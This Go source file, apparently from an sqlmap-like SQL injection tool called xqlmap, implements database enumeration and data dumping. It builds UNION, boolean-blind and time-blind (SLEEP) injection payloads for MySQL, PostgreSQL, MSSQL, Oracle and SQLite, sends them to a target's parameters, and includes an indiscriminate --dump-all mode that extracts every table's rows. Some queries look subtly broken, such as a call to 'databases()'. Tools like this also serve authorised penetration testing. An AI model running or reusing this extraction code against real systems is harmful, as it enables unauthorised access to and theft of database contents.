// Package enum turns a confirmed injection into answers: which DBMS, which
// databases, tables, columns, and rows.
//
// Strategy:
//   - UNION: extract direct results in one round trip (fastest, needs columns).
//   - Boolean-blind: ask `AND (SELECT ...) > '<token>'` per character, with the
//     bisection loop living in Rust (kernel.BlindExtract).
//   - Time-blind: same loop, oracle is a delay instead of a page diff.
package enum

import (
	"context"
	"fmt"
	"strings"
	"time"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/detect"
	"github.com/xqlmap/xqlmap/internal/httpx"
	"github.com/xqlmap/xqlmap/internal/kernel"
	"github.com/xqlmap/xqlmap/internal/logx"
	"github.com/xqlmap/xqlmap/internal/target"
)

// Enumerator executes extraction for one finding.
type Enumerator struct {
	Log    *logx.Logger
	HTTP   *httpx.Client
	Opts   *cli.Options
	Target *target.Target
}

// searchLike wraps a LIKE pattern so a DBMS-specific escape does not change the
// statement shape. `%` and `_` stay wildcards, which is what --search wants.
func searchLike(pat string) string { return "'" + strings.ReplaceAll(pat, "'", "''") + "'" }

// searchTokens splits `--search a,b` and `--search a b` the same way.
func searchTokens(v string) []string {
	var out []string
	for _, f := range strings.FieldsFunc(v, func(r rune) bool { return r == ',' || r == ' ' || r == ';' }) {
		if f != "" {
			out = append(out, f)
		}
	}
	return out
}

// runSearch implements `--search`: look for these tokens in table and column
// names (and in the statements sqlmap would call "banner"/comment columns when
// `-C` narrows it). Results are appended to the enumeration and logged, so the
// operator sees the same discovery sqlmap prints.
func (e *Enumerator) runSearch(ctx context.Context, d dialect, scope string, pt target.Point, out *Enumeration, get func(string) (string, error)) {
	tokens := searchTokens(e.Opts.Raw["search"])
	if len(tokens) == 0 {
		e.Log.Warnf("--search given without any search term")
		return
	}
	// Table names first: the cheap query and the most useful hit.
	q := fmt.Sprintf("SELECT %s FROM information_schema.tables WHERE table_schema=databases() AND ("+
		"%s)", d.concat("table_name"), strings.Join(likeOr("table_name", tokens, d.dbms), " OR "))
	if v, err := get(q); err == nil && strings.TrimSpace(v) != "" {
		names := splitClean(v)
		out.SearchTables = append(out.SearchTables, names...)
		e.Log.Infof("tables matching %s: %s", strings.Join(tokens, ","), strings.Join(names, ", "))
	}
	if len(out.SearchTables) == 0 {
		return
	}
	for _, tbl := range out.SearchTables {
		cq := fmt.Sprintf("SELECT %s FROM information_schema.columns WHERE table_schema=databases() AND table_name=%s AND (%s)",
			d.concat("column_name"), searchLike(tbl), strings.Join(likeOr("column_name", tokens, d.dbms), " OR "))
		if v, err := get(cq); err == nil && strings.TrimSpace(v) != "" {
			cols := splitClean(v)
			out.Extra["search_columns_"+tbl] = strings.Join(cols, ",")
			e.Log.Infof("columns in %s matching %s: %s", tbl, strings.Join(tokens, ","), strings.Join(cols, ", "))
		}
	}
}

// likeOr renders `col LIKE '%tok%' OR ...` for the dialect's concatenation.
func likeOr(col string, tokens []string, dbms string) []string {
	out := make([]string, 0, len(tokens))
	for _, t := range tokens {
		pat := "%" + t + "%"
		if strings.EqualFold(dbms, "MySQL") || strings.EqualFold(dbms, "MariaDB") {
			// MySQL also matches the token inside a longer name via LIKE.
			out = append(out, col+" LIKE "+searchLike(pat))
			continue
		}
		out = append(out, "LOWER("+col+") LIKE LOWER("+searchLike(pat)+")")
	}
	return out
}

// per-DBMS query fragments
type dialect struct {
	dbms      string
	current   string // current database/schema
	databases string
	tables    string // %s = database
	columns   string // %s = table
	concat    func(parts ...string) string
	rowLimit  int
}

func dialectFor(dbms string) dialect {
	switch strings.ToLower(dbms) {
	case "postgresql", "postgres":
		return dialect{"PostgreSQL", "current_database()",
			"SELECT string_agg(datname,',') FROM pg_database",
			"SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='%s'",
			"SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='%s'",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	case "mssql":
		return dialect{"MSSQL", "DB_NAME()",
			"SELECT STRING_AGG(name,',') FROM sys.databases",
			"SELECT STRING_AGG(name,',') FROM sys.tables",
			"SELECT STRING_AGG(name,',') FROM sys.columns WHERE object_id=OBJECT_ID('%s')",
			func(p ...string) string { return strings.Join(p, "+'~'+") }, 1}
	case "oracle":
		return dialect{"Oracle", "SYS_CONTEXT('USERENV','DB_NAME')",
			"SELECT LISTAGG(username,',') WITHIN GROUP (ORDER BY username) FROM all_users",
			"SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner='%s'",
			"SELECT LISTAGG(column_name,',') WITHIN GROUP (ORDER BY column_id) FROM all_tab_columns WHERE table_name='%s'",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	case "sqlite":
		return dialect{"SQLite", "'main'",
			"SELECT group_concat(name,',') FROM sqlite_master WHERE type='table'",
			"SELECT group_concat(name,',') FROM sqlite_master WHERE type='table' AND name='%s'",
			"SELECT group_concat(name,',') FROM pragma_table_info('%s')",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	default: // MySQL/MariaDB
		return dialect{"MySQL/MariaDB", "database()",
			"SELECT group_concat(schema_name SEPARATOR ',') FROM information_schema.schemata",
			"SELECT group_concat(table_name SEPARATOR ',') FROM information_schema.tables WHERE table_schema='%s'",
			"SELECT group_concat(column_name SEPARATOR ',') FROM information_schema.columns WHERE table_schema='%s'",
			func(p ...string) string { return strings.Join(p, ",0x7e,") }, 1}
	}
}

// Enumeration is the collected result, ready for JSON output.
type Enumeration struct {
	DBMS      string     `json:"dbms"`
	Databases []string   `json:"databases,omitempty"`
	Tables    []string   `json:"tables,omitempty"`
	Columns   []string   `json:"columns,omitempty"`
	Rows      [][]string `json:"rows,omitempty"`
	// SearchTables holds table names matched by --search.
	SearchTables []string `json:"search_tables,omitempty"`
	// TablesDump collects --dump-all output: one entry per table.
	TablesDump []TableDump       `json:"tables_dump,omitempty"`
	Extra      map[string]string `json:"extra,omitempty"`
}

// TableDump is the shape --dump-all produces for one table.
type TableDump struct {
	Table   string     `json:"table"`
	Columns []string   `json:"columns"`
	Rows    [][]string `json:"rows"`
}

// Run performs the requested enumeration goals against a finding.
func (e *Enumerator) Run(ctx context.Context, f detect.Finding) (*Enumeration, error) {
	dbms := f.DBMS
	if e.Opts.DBMS != "" {
		dbms = e.Opts.DBMS
	}
	if dbms == "" {
		dbms = "MySQL"
	}
	d := dialectFor(dbms)
	e.Log.InfoKV("enumerating", map[string]any{"dbms": d.dbms, "param": f.Param, "technique": f.Technique})
	out := &Enumeration{DBMS: d.dbms, Extra: map[string]string{}}

	pt := pointFor(e.Target, f)
	if pt == nil {
		return nil, fmt.Errorf("injection point %s disappeared", f.Param)
	}

	get := func(expr string) (string, error) {
		if strings.Contains(f.Technique, "UNION") {
			return e.unionExtract(ctx, *pt, expr)
		}
		if strings.Contains(f.Technique, "time") {
			return e.blindTimed(ctx, *pt, expr)
		}
		return e.blindValue(ctx, *pt, expr)
	}

	if name, err := get(d.current); err == nil && name != "" {
		out.Extra["current_database"] = name
	}
	scope := e.Opts.DB
	if scope == "" {
		scope = out.Extra["current_database"]
	}
	if scope == "" {
		scope = "public"
	}
	if e.Opts.EnumDBS || rawTruthy(e.Opts.Raw["get-dbs"]) {
		v, err := get(query("databases", d.dbms, scope, ""))
		if err != nil {
			return out, fmt.Errorf("database enumeration failed: %w", err)
		}
		out.Databases = splitClean(v)
		e.Log.Infof("databases: %s", strings.Join(out.Databases, ", "))
	}
	if e.Opts.EnumTables || e.Opts.EnumColumns || e.Opts.Dump ||
		rawTruthy(e.Opts.Raw["get-tables"]) || rawTruthy(e.Opts.Raw["dump-all"]) ||
		rawTruthy(e.Opts.Raw["search"]) || rawTruthy(e.Opts.Raw["get-columns"]) {
		v, err := get(query("tables", d.dbms, scope, ""))
		if err != nil {
			return out, fmt.Errorf("table enumeration failed: %w", err)
		}
		out.Tables = splitClean(v)
		e.Log.Infof("tables in %s: %s", scope, strings.Join(out.Tables, ", "))
	}
	if (e.Opts.EnumColumns || e.Opts.Dump) && e.Opts.Table != "" {
		v, err := get(query("columns", d.dbms, scope, e.Opts.Table))
		if err != nil {
			return out, fmt.Errorf("column enumeration failed: %w", err)
		}
		out.Columns = splitClean(v)
		e.Log.Infof("columns in %s: %s", e.Opts.Table, strings.Join(out.Columns, ", "))
	}
	if rawTruthy(e.Opts.Raw["search"]) {
		e.runSearch(ctx, d, scope, *pt, out, get)
	}
	// --dump-all: every table in the current database, dumped. This is the one
	// flag whose whole point is to be indiscriminate, so it is implemented as
	// exactly that rather than as a per-table loop the caller has to spell out.
	if rawTruthy(e.Opts.Raw["dump-all"]) && !e.Opts.Dump {
		for _, tbl := range out.Tables {
			v, err := get(query("columns", d.dbms, scope, tbl))
			if err != nil {
				e.Log.Warnf("columns of %s: %v", tbl, err)
				continue
			}
			cols := splitClean(v)
			if len(cols) == 0 {
				continue
			}
			rows, err := e.dumpRows(ctx, *pt, d, scope, tbl, cols, get)
			if err != nil {
				e.Log.Warnf("dump of %s: %v", tbl, err)
				continue
			}
			out.TablesDump = append(out.TablesDump, TableDump{Table: tbl, Columns: cols, Rows: rows})
			e.Log.Infof("dumped %s: %d row(s)", tbl, len(rows))
		}
	}
	if e.Opts.Dump && e.Opts.Table != "" && len(out.Columns) > 0 {
		rows, err := e.dumpRows(ctx, *pt, d, scope, e.Opts.Table, out.Columns, get)
		if err != nil {
			return out, err
		}
		out.Rows = rows
	}
	return out, nil
}

// rawTruthy reads a boolean from the compatibility store (Raw), where values
// arrive as "true"/"1"/"" depending on how the flag was written.
func rawTruthy(v string) bool {
	switch strings.ToLower(strings.TrimSpace(v)) {
	case "", "0", "false", "no", "off":
		return false
	}
	return true
}

func pointFor(t *target.Target, f detect.Finding) *target.Point {
	if t == nil {
		return nil
	}
	for i := range t.Points {
		if t.Points[i].Name == f.Param && t.Points[i].Location == f.Location {
			return &t.Points[i]
		}
	}
	return nil
}

func splitClean(s string) []string {
	s = strings.Trim(s, "~ ,")
	if s == "" {
		return nil
	}
	parts := strings.FieldsFunc(s, func(r rune) bool { return r == ',' || r == '~' || r == '\n' })
	var out []string
	for _, p := range parts {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

// ---------------------------------------------------------------- UNION path

func (e *Enumerator) unionExtract(ctx context.Context, pt target.Point, expr string) (string, error) {
	token := fmt.Sprintf("q%x", time.Now().UnixNano()&0xffffff)
	payload := fmt.Sprintf("%s' UNION SELECT %s,0x7e-- -", pt.Value, expr)
	_ = token
	r := e.fire(ctx, pt, payload)
	if r.Err != nil {
		return "", r.Err
	}
	body := string(r.Body)
	// Values between the first pair of tildes are what we injected.
	if i := strings.Index(body, "~"); i >= 0 {
		rest := body[i+1:]
		if j := strings.Index(rest, "~"); j > 0 {
			return strings.TrimSpace(rest[:j]), nil
		}
	}
	// Fallback: the payload expression may return the whole value.
	return "", fmt.Errorf("marker not reflected")
}

// ---------------------------------------------------------------- blind path

func (e *Enumerator) blindValue(ctx context.Context, pt target.Point, expr string) (string, error) {
	// Establish the two reference shapes: "AND 1=1" (true) vs "AND 1=2" (false).
	rt := e.fire(ctx, pt, pt.Value+"' AND 1=1-- -")
	rf := e.fire(ctx, pt, pt.Value+"' AND 1=2-- -")
	if rt.Err != nil || rf.Err != nil {
		return "", fmt.Errorf("reference requests failed")
	}
	if rt.Len == rf.Len && rt.Hash == rf.Hash {
		return "", fmt.Errorf("page does not respond to boolean predicates (no differential)")
	}
	refTrue, refFalse := rt.Len, rf.Len

	bin := fmt.Sprintf("ASCII(SUBSTRING((%s),{i},1)) {op} {ch}", expr)
	tpl := fmt.Sprintf("%s' AND (%s)-- -", pt.Value, bin)
	res, err := kernel.BlindExtract(tpl, 0, 64, "", func(ev kernel.Event) error {
		if ev.Type != "oracle" {
			return nil
		}
		r := e.fire(ctx, pt, ev.Payload)
		if r.Err != nil {
			return fmt.Errorf("oracle: %w", r.Err)
		}
		// Answer by proximity to the reference shapes.
		dTrue := abs(r.Len - refTrue)
		dFalse := abs(r.Len - refFalse)
		if dTrue < dFalse {
			return kernel.ErrTrue
		}
		return nil
	})
	if err != nil {
		return "", fmt.Errorf("blind extraction aborted: %w", err)
	}
	r, _ := res["result"].(map[string]any)
	v, _ := r["value"].(string)
	return v, nil
}

func (e *Enumerator) blindTimed(ctx context.Context, pt target.Point, expr string) (string, error) {
	bin := fmt.Sprintf("ASCII(SUBSTRING((%s),{i},1)) {op} {ch}", expr)
	tpl := fmt.Sprintf("%s' AND IF((%s),SLEEP(1),0)-- -", pt.Value, bin)
	var out strings.Builder
	res, err := kernel.BlindExtract(tpl, 0, 64, "", func(ev kernel.Event) error {
		if ev.Type != "oracle" {
			return nil
		}
		r := e.fire(ctx, pt, ev.Payload)
		if r.Err != nil {
			return fmt.Errorf("oracle: %w", r.Err)
		}
		if r.Elapsed >= 900*time.Millisecond {
			return kernel.ErrTrue
		}
		return nil
	})
	if err != nil {
		return "", err
	}
	if r, ok := res["result"].(map[string]any); ok {
		if v, ok := r["value"].(string); ok {
			out.WriteString(v)
		}
	}
	return out.String(), nil
}

func (e *Enumerator) dumpRows(ctx context.Context, pt target.Point, d dialect, db, table string, cols []string, get func(string) (string, error)) ([][]string, error) {
	exprs := make([]string, 0, len(cols))
	for _, c := range cols {
		exprs = append(exprs, c)
	}
	concat := d.concat(exprs...)
	rows := [][]string{}
	for i := 1; i <= 50; i++ {
		q := fmt.Sprintf("SELECT %s FROM %s.%s LIMIT 1 OFFSET %d", concat, db, table, i-1)
		v, err := get(q)
		if err != nil || strings.TrimSpace(v) == "" {
			break
		}
		rows = append(rows, strings.Split(v, "~"))
		e.Log.Infof("row %d: %s", i, v)
	}
	return rows, nil
}

func (e *Enumerator) fire(ctx context.Context, pt target.Point, value string) *httpx.Response {
	u, body, ck := e.Target.Request(pt, value, e.Opts.Cookie)
	extra := map[string]string{}
	if pt.Location == "COOKIE" && ck != "" {
		extra["Cookie"] = ck
	}
	e.Log.Payload(value)
	return e.HTTP.Do(ctx, e.Target.Method, u, body, extra)
}

func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}

// query asks the Rust metadata grammar for a dialect-correct statement, falling
// back to the compiled-in table if the kernel is unavailable.
func query(kind, dbms, scope, table string) string {
	if q, err := kernel.MetadataQuery(kind, dbms, scope, table); err == nil && q != "" {
		return q
	}
	d := dialectFor(dbms)
	switch kind {
	case "databases":
		return d.databases
	case "tables":
		return strings.ReplaceAll(d.tables, "%s", scope)
	case "columns":
		return strings.ReplaceAll(d.columns, "%s", table)
	}
	return ""
}
